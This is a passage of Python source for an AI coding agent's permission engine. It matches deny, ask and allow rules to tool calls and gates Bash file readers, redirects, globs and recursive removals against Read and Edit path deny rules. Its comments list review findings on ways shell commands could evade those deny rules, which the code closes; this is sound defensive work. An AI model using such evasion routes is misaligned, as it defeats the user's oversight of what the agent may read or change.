    DENY/ASK are never trust-gated). `mode` is one of default|acceptEdits|
    plan|auto|dontAsk|bypassPermissions."""

    @property
    def mode(self) -> str:
        """The engine's own mode, clamped to its parent engine's current one when it has a parent (perm_clamp)."""
        return _clamp.effective(self, self._mode) if self._parent_engine is not None else self._mode

    @mode.setter
    def mode(self, value: str) -> None:
        self._mode = value

    def __init__(self, *, deny_rules=None, ask_rules=None, allow_rules=None,
                 mode: str = "default", cwd, extra_dirs=None, print_mode: bool = False,
                 plan_file: Optional[Path] = None, parent=None):
        self.deny_rules = list(deny_rules or [])
        self.ask_rules = list(ask_rules or [])
        self.allow_rules = list(allow_rules or [])
        self._parent_engine = _clamp.ref(parent)  # 3.4.1.2 (ENGINE-5): a sub-agent's engine reads its parent's mode
        # 3.6.0.48 (A3, O829): the helpers' engines, which a deny or ask rule added to this session reaches too
        self._child_engines = weakref.WeakSet()
        if parent is not None and isinstance(getattr(parent, "_child_engines", None), weakref.WeakSet):
            parent._child_engines.add(self)
        self.mode = mode
        self.cwd = Path(cwd)
        self.extra_dirs = [Path(d) for d in (extra_dirs or [])]
        self.print_mode = print_mode
        # H6 scope C: plan mode's ONE writable path -- agent/planmode.py
        # computes this (honouring `plansDirectory`) once per session and
        # sets it here (a plain attribute, same as `self.mode` itself is
        # mutated in place on a plan_reply/ExitPlanMode transition) so
        # `_decide` can allow Write/Edit on exactly this file while every
        # other edit/write stays denied by the ordinary mode table below.
        self.plan_file: Optional[Path] = Path(plan_file) if plan_file else None
        # H9 finding 21: THIS session's `<session_dir>/tool-results/` spill directory, set by Session.__init__;
        # Read is allowed under it in every mode (the model re-reads output a tool it ran produced; the path is
        # random per session, so no rule could allow it).
        self.tool_results_dir: Optional[Path] = None
        # 3.6.0.48 L929: the folder the session's persistent shell is in, set by agent/policy_gate around the decision
        # of a model's Bash call (an earlier call's `cd` moved it); None: the walk starts in `cwd`
        self.bash_cwd = None
        # H4 scope C: a Skill tool's `allowed-tools` grant, live in
        # `allow_rules` (so every existing match path just works) but
        # marked here so `clear_temporary_allow_rules` (agent/loop.py's
        # Session.turn(), at the START of every new user turn -- D-CFG:
        # "until the next user message") can strip exactly these and only
        # these, never a rule the user themselves granted interactively.
        self._temp_allow_start: Optional[int] = None
        # external review finding 11 (2026-10-08): the index marker above
        # alone was UNSAFE -- a PERMANENT session grant arriving later in
        # the same turn (allow_session after a Skill's allowed-tools)
        # landed past the marker and got swept with the temporary ones.
        # The temporary rule OBJECTS are tracked here too, so the sweep
        # removes exactly those by identity, marker or not.
        self._temp_allow_rules: list = []
        # Halo 3.0.3.0 (the Orchestra): extra checks consulted by decide()
        # AFTER the base decision when it is allow or ask -- each has
        # `check(tool_name, tool_input, decision, engine) -> Decision|None`
        # (orchestra/guard.py's ClaimGuard). A deny always stands.
        self.guards: list = []

    def set_plan_file(self, path) -> None:
        """Called when a session enters plan mode (agent/planmode.py, both
        the `--permission-mode plan` startup path and a model-initiated
        `EnterPlanMode` mid-session) -- mutates the SAME engine instance
        every ToolContext/tool_registry.dispatch call already shares, so
        the very next Write/Edit decide() call sees it with no extra
        plumbing (mirrors `self.mode` itself being a plain mutable
        attribute for the same reason)."""
        self.plan_file = Path(path) if path else None

    def add_session_rule(self, rule_text: str, action: str = "allow", *, temporary: bool = False) -> bool:
        """H5c finding 9: general form of `add_session_allow_rule` below --
        a PermissionRequest hook's own `updatedPermissions` `addRules`
        entry can add a deny/ask rule too, not just allow (Claude Code's
        real `PermissionUpdate` shape carries its own `behavior`). In-
        memory only, same as `add_session_allow_rule` (never written to
        disk -- that stays the UI's "always" -> `add_allow_rule` path).
        Returns True when the text parsed into a usable rule for `action`."""
        rule = parse_rule(rule_text, source="session", base_dir=self.cwd, action=action)
        if rule is None or rule.kind == "invalid":
            return False
        target = {"allow": self.allow_rules, "deny": self.deny_rules, "ask": self.ask_rules}.get(action)
        if target is None:
            return False
        if action == "allow" and temporary:
            if self._temp_allow_start is None:
                self._temp_allow_start = len(self.allow_rules)
            self._temp_allow_rules.append(rule)  # finding 11: identity, not just index
        target.append(rule)
        if action in ("deny", "ask"):
            self._reach_helpers(rule, action)
        return True

    def _reach_helpers(self, rule: "Rule", action: str) -> None:
        """3.6.0.48 (A3, O829): a deny or ask rule added to the running session holds for the helpers already
        running (their engines copied the rules once, at their start) and theirs; an allow rule stays this one's."""
        for child in list(self._child_engines):
            rules = child.deny_rules if action == "deny" else child.ask_rules
            if not any(r is rule for r in rules):
                rules.append(rule)
                child._reach_helpers(rule, action)

    def add_session_allow_rule(self, rule_text: str, *, temporary: bool = False) -> bool:
        """Teach THIS session one more allow rule (U2's `allow_session` /
        `allow_always` answers, or -- `temporary=True` -- a Skill's own
        `allowed-tools`). In-memory only -- nothing is written to disk
        here; the UI's "always" path is what calls `add_allow_rule`
        separately, into `.claude/settings.local.json`. Returns True when
        the text parsed into a usable rule."""
        rule = parse_rule(rule_text, source="session", base_dir=self.cwd, action="allow")
        if rule is None or rule.kind == "invalid":
            return False
        if temporary:
            if self._temp_allow_start is None:
                self._temp_allow_start = len(self.allow_rules)
            self._temp_allow_rules.append(rule)  # finding 11: identity, not just index
        self.allow_rules.append(rule)
        return True

    def clear_temporary_allow_rules(self) -> None:
        """Called at the start of every new user turn -- drops every rule
        a Skill's `allowed-tools` added THIS turn (D-CFG: "until the next
        user message"), never a rule the user granted interactively via
        `allow_session`/`allow_always` (those call `add_session_allow_rule`
        with `temporary=False`, the default, and are never in this range)."""
        # external review finding 11: remove the temporary rules BY
        # IDENTITY -- the old index sweep also deleted any PERMANENT
        # session grant that happened to be added later in the same turn.
        temp_ids = {id(r) for r in self._temp_allow_rules}
        if temp_ids:
            self.allow_rules[:] = [r for r in self.allow_rules if id(r) not in temp_ids]
        self._temp_allow_rules = []
        self._temp_allow_start = None

    def working_dirs(self) -> list:
        return [self.cwd] + self.extra_dirs

    def _in_working_dirs(self, path: Path) -> bool:
        target = _abs_posix(path)
        for wd in self.working_dirs():
            wd_posix = _abs_posix(wd)
            if target == wd_posix or target.startswith(wd_posix + "/"):
                return True
        return False

    def _resolve_target_path(self, path_str: str) -> Optional[Path]:
        if not path_str or not isinstance(path_str, str):
            return None  # review item 21: a non-string path names nothing
        p = Path(_ps.windows_drive_path(path_str))  # 3.6.0.51: `/c/x` is C:/x on Windows, as Git Bash reads it
        return p if p.is_absolute() else (self.cwd / p)

    # ---- generic (non-Bash) rule matching --------------------------------

    def _rule_matches(self, rule: Rule, tool_name: str, tool_input: dict, tool, *, action: str) -> bool:
        if rule.kind == "invalid":
            return False

        if rule.kind == "bare":
            return rule.tool == tool_name
        if rule.kind == "tool_glob":
            return fnmatch.fnmatchcase(tool_name, rule.tool)
        if rule.kind in ("mcp_server", "mcp_server_all", "mcp_tool"):
            # finding 15: the SERVER part is glob-matched (`mcp__*`,
            # `mcp__gith*`) via the shared _mcp_server_matches, not a
            # literal `==`/`startswith` against the whole pattern string.
            if not tool_name.startswith("mcp__"):
                return False
            rest = tool_name[len("mcp__"):]
            has_tool_part = "__" in rest
            server = rest.split("__", 1)[0] if has_tool_part else rest
            if rule.kind == "mcp_server_all":
                return has_tool_part and _mcp_server_matches(rule.tool, server)
            if rule.kind == "mcp_tool":
                return has_tool_part and _mcp_server_matches(rule.tool, server) \
                    and fnmatch.fnmatchcase(rest.split("__", 1)[1], rule.value or "")
            return _mcp_server_matches(rule.tool, server)  # mcp_server: whole-server, tool part optional
        if rule.kind == "agent":
            return tool_name == "Agent" and (tool_input.get("subagent_type") or tool_input.get("agent_type")) == rule.value
        if rule.kind == "skill":
            return tool_name == "Skill" and tool_input.get("skill") == rule.value
        if rule.kind == "skill_prefix":
            val = _str_field(tool_input, "skill")
            return tool_name == "Skill" and (val == rule.value or val.startswith(rule.value + " "))
        if rule.kind == "domain":
            if tool_name == "Browser" and rule.tool == "Browser":
                return domain_rule_matches(rule.value, browser_address(tool_input, tool))
            return tool_name == "WebFetch" and domain_rule_matches(rule.value, _str_field(tool_input, "url"))
        if rule.kind == "param":
            return tool_name == rule.tool and str(tool_input.get(rule.param_key)) == rule.param_value
        if rule.kind == "path":
            # finding 6: a lone `!`-rule must NEVER be decided in isolation
            # (that would make it "every path except this one") -- path
            # rules are only ever evaluated TOGETHER, as a group, by
            # `_path_rule_hit` below; this generic per-rule scanner always
            # skips them.
            return False
        if rule.kind in ("exact", "prefix", "glob"):
            if rule.tool != tool_name:
                return False
            if tool_name == "PowerShell":
                return powershell_rule_matches(rule.kind, rule.value, _str_field(tool_input, "command"))
            content = tool.permission_content(tool_input) if tool is not None else ""
            return _pattern_matches_text(rule.kind, rule.value, content)
        return False

    def _match_any(self, rules: list, tool_name: str, tool_input: dict, tool, *, action: str) -> Optional[Rule]:
        for rule in rules:
            if self._rule_matches(rule, tool_name, tool_input, tool, action=action):
                return rule
        return None

    # ---- path rules get their OWN group evaluation, same reasoning as
    # Bash above: a `!`-rule only means anything relative to the OTHER
    # path rules in the SAME list (finding 6), so it can never be decided
    # one rule at a time. ---------------------------------------------------

    def _path_rule_hit(self, rules: list, tool_name: str, tool_input: dict, tool, *, action: str) -> Optional[Rule]:
        """Gitignore-style path-rule evaluation for ONE rule list (deny_rules
        / ask_rules / allow_rules): the first NON-negated rule that matches
        the resolved target is a hit, UNLESS some `!`-rule in the SAME list
        also matches that target -- a negation only ever CANCELS a match,
        it never creates one by itself."""
        applicable = _applicable_path_rule_source_tools(tool_name, action)
        if not applicable:
            return None
        path_rules = [r for r in rules if r.kind == "path" and r.tool in applicable]
        if not path_rules:
            return None
        path_str = tool.permission_content(tool_input) if tool is not None else _str_field(tool_input, "file_path")
        target = self._resolve_target_path(path_str)
        if target is None:
            return None
        target_posix = _abs_posix(target)
        any_depth = action in ("deny", "ask")
        # finding 16 (Windows): the name the OS opens, for deny/ask only.
        target_forms = [target_posix]
        if any_depth and _IS_WINDOWS:
            normalized = _win_normalize_posix(target_posix)
            if normalized != target_posix:
                target_forms.append(normalized)

        def _rule_regex(r: Rule):
            base = r.base_dir or self.cwd
            regex, _is_abs = path_rule_regex(r.value, base, any_depth=any_depth)
            return regex

        def _hits(r: Rule) -> bool:
            regex = _rule_regex(r)
            return any(regex.match(form) for form in target_forms)

        positive_hit: Optional[Rule] = None
        for r in path_rules:
            if not r.negated and _hits(r):
                positive_hit = r
                break
        if positive_hit is None:
            return None
        for r in path_rules:
            if r.negated and _hits(r):
                return None  # the exception cancels the positive hit
        return positive_hit

    # ---- Bash gets its OWN path: "every segment" is a property of the
    # WHOLE allow-rule list, not any one rule in isolation, so it can never
    # be answered by _match_any's one-rule-at-a-time loop. -----------------

    _BASH_FILE_READERS = frozenset({
        "cat", "head", "tail", "less", "more", "strings", "od", "hexdump", "xxd", "nl",
        "tac", "rev", "zcat", "bzcat", "xzcat", "file", "stat", "wc", "md5sum", "sha256sum",
        # finding 15: searchers, stream editors and copiers read the file too
        "grep", "egrep", "fgrep", "rg", "ag", "sed", "awk", "gawk", "mawk", "cp", "tar",
        "sort", "uniq", "cut", "paste", "diff", "cmp", "jq", "bat", "base64", "sha1sum", "sha512sum",
        # 3.6.0.48 (FIX2-A, L951): the read-only list's verbs that print a file
        "fold", "fmt", "expand", "unexpand", "pr", "column", "tsort", "comm",
    })
    # readers whose first non-option word is a pattern / script, not a path
    _BASH_PATTERN_FIRST = frozenset({"grep", "egrep", "fgrep", "rg", "ag", "sed", "awk", "gawk", "mawk", "jq"})
    _REDIRECT_IN_RE = re.compile(r"(?<![<>&])<(?![<(&>])\s*(\S+)")
    # > file, >> file, 1> file, 2> file, &> file, &>> file, >| file, >& file (3.6.0.48 FIX2-A: the last three)
    _REDIRECT_OUT_RE = re.compile(r"(?<![>&])&?>>?(?:\||&(?![\d-]))?\s*(\S+)")
    # finding 54 (3.3.11.0 security review M2): redirect-OUT targets
    # checked against Edit/Write path deny rules (line mirrors _REDIRECT_IN_RE)
    _PATTERN_LONG = ("--regexp", "--expression")
    _PATTERN_FILE_LONG = ("--file", "--from-file", "--files-from")

    def _bash_reader_paths(self, head: str, args: list) -> list:
        """The path-like words of one reader command: every non-option
        argument, the value of `--opt=value`, and for `cp` only the sources.
        For a pattern-first reader (grep/sed/awk/jq...) the first non-option
        word is the pattern/script and is skipped -- unless an option already
        supplied it: `-e X`/`-f FILE`, glued `-eX`/`-fFILE`/`-nep`, or
        `--regexp=X`/`--expression=X`/`--file=FILE` (review item 19). Options
        of other readers (`cat -e`, `tail -f`) never consume a word."""
        paths: list = []
        pattern_first = head in self._BASH_PATTERN_FIRST
        pattern_given = not pattern_first
        positional: list = []
        skip_next = False
        for tok in args:
            if skip_next:
                skip_next = False
                continue
            if pattern_first and tok.startswith("--"):
                name, eq, value = tok.partition("=")
                if name in self._PATTERN_LONG:
                    pattern_given, skip_next = True, not eq
                    continue
                if name in self._PATTERN_FILE_LONG:
                    pattern_given = True
                    if eq:
                        paths.append(value)
                    continue
            if pattern_first and tok.startswith("-") and not tok.startswith("--") and tok != "-":
                for k, ch in enumerate(tok[1:], start=1):
                    if not ch.isalpha():
                        break
                    if ch in "ef":
                        pattern_given = True
                        glued = tok[k + 1:]
                        if ch == "e" and not glued:
                            skip_next = True
                        elif ch == "f" and glued:
                            paths.append(glued)
                        break
                continue
            if tok.startswith("--") and "=" in tok:
                paths.append(tok.split("=", 1)[1])
                continue
            if tok.startswith("-") and tok != "-":
                continue
            if not pattern_given:
                pattern_given = True
                continue
            positional.append(tok)
        to_dir = any(a in ("-t", "--target-directory") or a.startswith("--target-directory=") for a in args)
        if head == "cp" and not to_dir and len(positional) > 1:
            positional = positional[:-1]  # the last word is the destination
        return paths + positional

    @staticmethod
    def _reader_walks_dirs(head: str, args: list) -> bool:
        """review item 19: readers that read every file below a directory
        operand (`grep -r`, `rg`, `ag`, `cp -r`, `tar c`)."""
        flags = [a for a in args if a.startswith("-") and a != "-"]
        short = "".join(a[1:].split("e", 1)[0].split("f", 1)[0] for a in flags if not a.startswith("--"))
        if head in ("rg", "ag"):
            return True
        if head in ("grep", "egrep", "fgrep"):
            return "r" in short or "R" in short or any(
                a in ("--recursive", "--dereference-recursive", "--directories=recurse") for a in flags)
        if head == "cp":
            return any(c in short for c in "rRa") or any(a in ("--recursive", "--archive") for a in flags)
        if head == "tar":
            first = args[0] if args else ""
            return "c" in first.lstrip("-") or "--create" in args
        return False

    # 3.6.0.46 perms:P4 (r2): the cwd of a P1 piece (below) for the Read/Edit path checks: not followed, so its
    # relative words are not read at all; a None cwd (a `cd` the engine cannot follow) meets every rule instead
    _NO_CWD_GUESS = object()

    def _bash_read_units(self, command: str, cwd: "Optional[Path]", _depth: int = 0, *, pieces_cwd=None) -> list:
        """[(fragment, cwd in effect)] for every command-line fragment a
        reader could hide in: the segments, the `$()`/backtick/group bodies'
        segments, and exec/`-c` payloads (review item 2: each fragment keeps
        the cwd in effect at ITS point, a subshell's `cd` stays inside it)."""
        units: list = []
        pairs, _final = self._bash_cwd_walk(command, cwd)
        for seg, seg_cwd in pairs:
            units.append((seg, seg_cwd))
            if _depth >= 3:
                continue
            subs, groups = _scan.span_bodies(seg, nested=False)
            for part in subs + groups + _segment_payloads(seg):
                units.extend(self._bash_read_units(part, seg_cwd, _depth + 1))
        if _depth == 0:  # 3.6.0.46 perms:P1: every piece of every group too, its cwd unknown (no relative guess)
            seen = {seg for seg, _c in pairs}
            units.extend((piece, pieces_cwd) for piece in _deny_segments(command) if piece not in seen)
        return units

    def _bash_read_deny_hit(self, command: str, action: str = "deny") -> Optional[Rule]:
        """vibes/review.md finding 10: a Read deny/ask PATH rule also gates
        Bash file-reader commands. For every segment whose effective
        command is a reader, every non-option argument is resolved against
        the cwd in effect for that segment and tested against the Read path
        rules -- one hit fires. Nothing happens when no Read path rule exists
        (the overwhelmingly common case -- zero added friction). `~`/`$HOME`/
        `$PWD` words and `{a,b}` braces expand, `< file` redirections count,
        glob words expand, and a recursive reader's directory operand is
        walked (bounded). A relative word under an unknown cwd (`cd $X`) is
        not resolved -- no guess at what it names: it meets every Read rule
        (3.6.0.46 perms:P4 r2), as an unresolved `$VAR` word does."""
        rules = self.deny_rules if action == "deny" else self.ask_rules
        if not any(r.kind == "path" and r.tool == "Read" for r in rules):
            return None
        glob_opts = _ps.sets_glob_options(command)  # 3.6.0.48 (A2, L955)
        for seg, cwd in self._bash_read_units(command, self._bash_start(), pieces_cwd=self._NO_CWD_GUESS):
            hit = self._bash_unit_read_hit(seg, cwd, rules, action, glob_opts)
            if hit is not None:
                return hit
        return None

    def _bash_write_deny_hit(self, command: str, action: str = "deny") -> Optional[Rule]:
        """finding 54 (3.3.11.0 M2): a redirect-OUT target (> file, &> file, >> file) is gated by Edit/Write path
        deny rules like a redirect-IN target by Read rules; 3.4.1.2 (ENGINE-4) adds what cp, mv, install, ln, tee,
        rm, unlink, shred, truncate and dd write or remove (permissions_bash_io.write_targets)."""
        rules = self.deny_rules if action == "deny" else self.ask_rules  # "ask": _decide_bash and run_consent.lift
        if not any(r.kind == "path" and r.tool == "Edit" for r in rules):
            return None
        glob_opts = _ps.sets_glob_options(command)  # 3.6.0.48 (A2, L955)
        for seg, cwd in self._bash_read_units(command, self._bash_start(), pieces_cwd=self._NO_CWD_GUESS):
            guess = cwd is not self._NO_CWD_GUESS
            cwd = cwd if guess else None
            trees = set(_bash_io.removed_trees(_deny_tokens(seg)))  # 3.6.0.48 (A3, L1081): `rm -r` / `mv` folders
            for m in self._REDIRECT_OUT_RE.findall(seg) + _bash_io.write_targets(_deny_tokens(seg)):
                walk = m in trees
                m = m.strip("'\"").strip()  # r3: and the quotes inside a word (`"$HOME"/x`), as bash removes them
                m = m.replace('"', "") if ("$" in m or "`" in m) else m
                m = re.sub(r"\$[$?!#]", "0", m)  # r3: `$$`, `$?`, `$!`, `$#` expand to digits only (`/tmp/out.$$`)
                raw = _ps.expand_pwd_token(_ps.expand_home_token(m), cwd)
                for tok in _words.brace_expand(_ps.expand_home_token(raw)):
                    if any(ch in tok for ch in "$`"):  # 3.6.0.46 r3: a target Halo cannot place, as a reader's word
                        hit = self._first_path_rule(rules, "Edit")
                        if hit is not None:
                            return hit
                        continue
                    if any(ch in tok for ch in "<>{}"):
                        continue
                    for tok in self._bash_drive_readings(tok, cwd):
                        rooted = Path(tok).is_absolute() or tok.startswith(("/", "\\"))
                        if not rooted and cwd is None:
                            hit = self._first_path_rule(rules, "Edit") if guess else None
                            if hit is not None:  # 3.6.0.46 perms:P4 (r2): after a `cd` the engine cannot follow
                                return hit
                            continue
                        targets, unsure = [tok], None
                        if any(ch in tok for ch in "*?[") or _ps.glob_unread_by_python(tok):
                            targets, unsure = self._bash_glob(tok if rooted else str(cwd / tok))  # r3: as a reader's
                            if glob_opts:  # 3.6.0.48 (A2, L955): `shopt -s dotglob` ... in the line
                                unsure = _ps.bash_glob_for_python(tok if rooted else str(cwd / tok))
                        for t in targets:
                            target = Path(t) if (Path(t).is_absolute() or rooted) else (cwd / t)
                            hit = self._path_rule_hit(rules, "Edit", {"file_path": str(target)}, None, action=action)
                            if hit is None and walk:  # review (bash-rules#2): `rm -rf link/` follows the link
                                hit = self._tree_write_hit(rules, target, action,
                                                           follow=t.endswith(("/", "\\", "/.", "\\.")))
                            if hit is not None:
                                return hit
                        if unsure is not None:
                            hit = self._folder_rule_hit(rules, unsure, action, tool="Edit", dots=glob_opts,
                                                        walks=glob_opts)
                            if hit is not None:
                                return hit
        return None

    def _tree_write_hit(self, rules: list, target: Path, action: str, follow: bool = False) -> Optional[Rule]:
        """3.6.0.48 (A3, L1081): a folder a recursive `rm` or a `mv` takes away: the first Edit path rule that names
        a file or folder in it (bounded walk, a cheap name match first; past 100000 entries, a rule that may name something below it), or None.
        A link (or a junction) is taken away itself, not what it points to; a folder that is not there holds nothing.
        Review (bash-rules#2): `follow` (the word ends in `/`, as in `rm -rf link/`): a link is followed, as rm and mv
        follow it then, and the folder is walked under the link's name and under its real one."""
        try:
            link = target.is_symlink() or _is_junction(target)
            if (link and not follow) or not target.is_dir():
                return None
        except OSError:
            return None
        if link:
            hit = self._tree_write_hit(rules, Path(os.path.realpath(str(target))), action)
            if hit is not None:
                return hit
        tools = _applicable_path_rule_source_tools("Edit", action)
        regexes = [path_rule_regex(r.value, r.base_dir or self.cwd, any_depth=True)[0]
                   for r in rules if r.kind == "path" and r.tool in tools and not r.negated]
        top = str(target)
        top_posix = _abs_posix(target)
        seen = 0
        for root, dirs, files in os.walk(top):
            rel = os.path.relpath(root, top).replace("\\", "/")
            here = top_posix if rel == "." else f"{top_posix.rstrip('/')}/{rel}"
            for name in dirs + files:
                seen += 1
                if seen > 100000:
                    return self._folder_rule_hit(rules, top, action, walks=True, tool="Edit")
                posix = f"{here.rstrip('/')}/{name}"
                forms = [posix, _win_normalize_posix(posix)] if _IS_WINDOWS else [posix]
                if not any(rx.match(f) for rx in regexes for f in forms):
                    continue  # the cheap reading first; a possible hit is decided by the full check (negations)
                hit = self._path_rule_hit(rules, "Edit", {"file_path": os.path.join(root, name)}, None, action=action)
                if hit is not None:
                    return hit
        return None

    @staticmethod
    def _bash_drive_readings(tok: str, cwd: "Optional[Path]") -> list:
        """3.6.0.46 perms:P4: the word as Git Bash opens it when its `..` climbs past the drive's root, and (r2, M1)
        beside it the drive path a climb that goes on with `c/`, `cygdrive/c/` or `proc/` may be. 3.6.0.48 (A2): and
        the real folder of a word in Git Bash's own folders (`/tmp/x` is %TEMP%/x) or of a climb from a cwd there."""
        real = [d for d in (_ps.bash_mount_real_path(tok),) if d]
        if cwd is None:
            return [tok] + real
        out = [_ps.bash_relative_drive_path(tok, cwd) or tok] + [
            d for d in (_ps.bash_mount_drive_path(tok, cwd),) if d] + real
        rel = _ps.bash_mount_relative_path(tok, cwd)
        if rel is not None and not _ps.same_path(rel, cwd / out[0]):
            out.append(rel)
        return out

    @staticmethod
    def _first_path_rule(rules: list, tool: str) -> Optional[Rule]:
        """3.6.0.46 perms:P4 (r2): the rule a word the engine cannot place is held to: the first `tool` path rule."""
        return next((r for r in rules if r.kind == "path" and r.tool == tool and not r.negated), None)

    def _bash_unit_read_hit(self, seg: str, cwd: "Optional[Path]", rules: list, action: str,
                            glob_opts: bool = False) -> Optional[Rule]:
        guess = cwd is not self._NO_CWD_GUESS  # a P1 piece: its relative words are not read
        cwd = cwd if guess else None
        tokens = _deny_tokens(seg)
        words = [m.strip("'\"") for m in self._REDIRECT_IN_RE.findall(seg)]
        walks = _bash_io.source_walks(tokens)  # 3.6.0.48 (A2): scp -r / rsync -a / zip -r send a folder's files
        head = _bash_io._head(tokens)  # 3.6.0.48 (FIX2-A): `cat.exe` on Windows too
        words += _bash_io.read_sources(tokens)  # 3.4.1.2 (ENGINE-4): mv's / ln's sources, dd if=, truncate -r
        if tokens:
            if head in self._BASH_FILE_READERS:
                operands = self._bash_reader_paths(head, tokens[1:])
                words += operands
                walks = self._reader_walks_dirs(head, tokens[1:])
                if walks and not operands and head != "cp" and guess:
                    words.append(".")  # `grep -r X` / `rg X` search the cwd
        skip_hidden = head in ("rg", "ag") and not any(
            t in ("--hidden", "-.") or re.fullmatch(r"-u+", t) or t == "--unrestricted" for t in tokens)
        for raw in words:
            raw = _ps.expand_pwd_token(_ps.expand_home_token(raw), cwd)
            for tok in _words.brace_expand(raw):
                tok = _ps.expand_home_token(tok)
                if any(ch in tok for ch in "<>{}$`"):
                    # finding 54 (3.3.11.0 security review M1): an
                    # unresolved path ($VAR, backtick) cannot be checked
                    # against Read path rules, so pretend it matched every
                    # Read deny/ask rule rather than silently skipping it.
                    if rules:
                        return rules[0]
                    continue
                for tok in self._bash_drive_readings(tok, cwd):
                    rooted = Path(tok).is_absolute() or tok.startswith(("/", "\\"))
                    if not rooted and cwd is None:
                        hit = self._first_path_rule(rules, "Read") if guess else None
                        if hit is not None:  # 3.6.0.46 perms:P4 (r2): after a `cd` the engine cannot follow
                            return hit
                        continue
                    targets, unsure = [tok], None
                    if any(ch in tok for ch in "*?[") or _ps.glob_unread_by_python(tok):
                        targets, unsure = self._bash_glob(tok if rooted else str(cwd / tok))
                        if glob_opts:  # 3.6.0.48 (A2, L955): `shopt -s dotglob` ... in the line: any file below
                            unsure = _ps.bash_glob_for_python(tok if rooted else str(cwd / tok))
                    for t in targets:
                        target = Path(t) if (Path(t).is_absolute() or rooted) else (cwd / t)
                        hit = self._path_rule_hit(rules, "Read", {"file_path": str(target)}, None, action=action)
                        if hit is None and walks:
                            hit = self._dir_rule_hit(rules, target, action, skip_hidden=skip_hidden,
                                                     cap=self._BASH_WALK_CAP)
                        if hit is not None:
                            return hit
                    hit = self._folder_rule_hit(rules, unsure, action, walks=walks or glob_opts) \
                        if unsure is not None else None
                    if hit is not None:
                        return hit
        return None

    @staticmethod
    def _bash_glob(word: str) -> tuple:
        """3.6.0.46 perms:P4 (r2): (up to 200 files a glob word names, read by Python's glob with bash's `[^x]` as
        `[!x]`; the word's literal folder when that reading may miss a file bash opens -- a class or an extended
        pattern Python does not read, no match at all, or more than 200 -- else None)."""
        import glob as _glob
        import itertools
        pattern = _ps.bash_glob_for_python(word)
        try:
            found = list(itertools.islice(_glob.iglob(pattern), 201))
        except (OSError, ValueError):
            found = []
        if found and len(found) <= 200 and not _ps.glob_unread_by_python(pattern):
            return found, None
        return found[:200], pattern

    def _folder_rule_hit(self, rules: list, pattern: str, action: str, *, walks: bool = False, tool: str = "Read",
                         dots: bool = True) -> Optional[Rule]:
        """3.6.0.46 perms:P4 (r2): the first Read path rule that may name a file at or below the literal folder of
        the glob word `pattern` (as written or resolved) that the word's own parts can reach (any file below it,
        for a reader that walks folders), or None. r3: `tool="Edit"` for a write target; `dots=False` holds bash's
        own rule that `*` and `?` do not start a dot name, as Python's glob of the found files does."""
        from halo_harness.permissions_paths import rule_reaches_folder
        folder = _ps.glob_literal_folder(pattern)
        rest = None if walks else pattern.replace("\\", "/")[len(folder):]
        tools = _applicable_path_rule_source_tools(tool, action)
        forms = {folder or "/"}
        try:
            forms.add(_abs_posix(folder or "/"))
        except (OSError, ValueError):
            pass
        for r in rules:
            if r.kind == "path" and r.tool in tools and not r.negated and any(
                    rule_reaches_folder(r.value, _abs_posix(r.base_dir or self.cwd), f, rest=rest,
                                        windows=_IS_WINDOWS, dots=dots) for f in forms):
                return r
        return None

    # ---- finding 15: Grep/Glob reach files below a directory ---------------

    def read_denied(self, path) -> bool:
        """True when a Read DENY path rule covers `path`. Grep and Glob call
        this for each file they would return (tools/grep_tool.py,
        tools/glob_tool.py), so a directory-wide search skips the files the
        user's `Read(...)` deny rules name. No Read path deny rule -> False
        without touching the filesystem."""
        if not any(r.kind == "path" and r.tool == "Read" for r in self.deny_rules):
            return False
        return self._path_rule_hit(self.deny_rules, "Read", {"file_path": str(path)}, None,
                                   action="deny") is not None

    #: 3.6.0.48 review (bash-rules#4): the files a Bash line's folder walk reads before it answers by the folder
    _BASH_WALK_CAP = 100000

    def _dir_rule_hit(self, rules: list, target: Path, action: str, *, skip_hidden: bool = False,
                      cap: int = 0) -> Optional[Rule]:
        """Bounded walk of directory `target`: the first file a Read path
        rule in `rules` names, or None (also None when `target` is no
        directory or the walk passes 20000 files). 3.6.0.48 review: a cheap
        name match first, the full check for a possible hit or a link
        (bash-rules#5); `cap` (a Bash line's walk): past `cap` files, a rule
        that may name a file below the folder, not None (bash-rules#4)."""
        try:
            if not target.is_dir():
                return None
        except OSError:
            return None
        any_depth = action in ("deny", "ask")
        tools = _applicable_path_rule_source_tools("Read", action)
        regexes = [path_rule_regex(r.value, r.base_dir or self.cwd, any_depth=any_depth)[0]
                   for r in rules if r.kind == "path" and r.tool in tools and not r.negated]
        if not regexes:
            return None
        seen = 0
        stack = [(str(target), _abs_posix(target))]  # os.walk's order; a junction's files go by its real name
        while stack:
            root, here = stack.pop()
            try:
                with os.scandir(root) as it:
                    entries = list(it)
            except OSError:
                continue
            below = []
            for e in entries:
                try:
                    is_dir, is_link = e.is_dir(), e.is_symlink()
                except OSError:
                    is_dir, is_link = False, False
                if is_dir:
                    if not is_link and e.name not in (".git", "node_modules") \
                            and not (skip_hidden and e.name.startswith(".")):
                        reparse = _IS_WINDOWS and getattr(e.stat(follow_symlinks=False), "st_file_attributes",
                                                          0) & 0x400
                        below.append((e.path, _abs_posix(e.path) if reparse else f"{here.rstrip('/')}/{e.name}"))
                    continue
                if skip_hidden and e.name.startswith("."):
                    continue
                seen += 1
                if seen > (cap or 20000):
                    return self._folder_rule_hit(rules, str(target), action, walks=True) if cap else None
                posix = f"{here.rstrip('/')}/{e.name}"
                forms = [posix, _win_normalize_posix(posix)] if (_IS_WINDOWS and any_depth) else [posix]
                if not is_link and not any(rx.match(f) for rx in regexes for f in forms):
                    continue  # the cheap reading first; a possible hit is decided by the full check (negations)
                hit = self._path_rule_hit(rules, "Read", {"file_path": e.path}, None, action=action)
                if hit is not None:
                    return hit
            stack.extend(reversed(below))
        return None

    def _dir_read_ask_hit(self, tool_name: str, tool_input: dict) -> Optional[Rule]:
        """A Grep/Glob whose directory holds a file a Read ASK rule names is
        asked about as a whole (a result list cannot be half-asked). Bounded
        walk; only runs when a Read ask path rule exists."""
        if tool_name not in ("Glob", "Grep"):
            return None
        if not any(r.kind == "path" and r.tool == "Read" for r in self.ask_rules):
            return None
        target = self._resolve_target_path(_str_field(tool_input, "path")) or self.cwd
        return self._dir_rule_hit(self.ask_rules, target, "ask")

    def _decide_bash(self, tool_input: dict) -> Decision:
        command = _str_field(tool_input, "command")
        bash_rules = lambda rs: [r for r in rs if r.tool == "Bash"]  # noqa: E731

        deny_bare = [r for r in bash_rules(self.deny_rules) if r.kind == "bare"]
        if deny_bare:
